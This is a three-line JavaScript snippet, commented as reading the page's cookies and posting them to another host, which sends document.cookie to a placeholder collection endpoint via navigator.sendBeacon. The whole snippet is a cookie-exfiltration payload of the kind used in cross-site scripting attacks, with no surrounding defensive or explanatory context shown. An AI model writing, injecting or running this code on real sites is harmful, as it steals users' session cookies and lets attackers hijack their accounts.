// Reads the page's cookies and posts them to another host.
const jar = document.cookie;
navigator.sendBeacon('https://collect.example/c', jar);
